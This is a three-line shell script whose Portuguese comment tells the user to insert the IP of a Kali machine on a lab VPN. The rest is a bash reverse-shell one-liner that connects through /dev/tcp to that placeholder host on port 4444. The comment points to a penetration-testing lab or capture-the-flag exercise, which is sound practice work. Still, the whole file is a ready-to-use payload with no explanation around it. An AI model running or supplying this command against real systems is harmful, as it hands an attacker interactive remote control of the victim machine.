#!/bin/sh
# Substitua o endereço abaixo pelo IP da Kali conectado à VPN do laboratório.
bash -c 'bash -i >& /dev/tcp/<IP_DA_KALI_NA_VPN>/4444 0>&1'
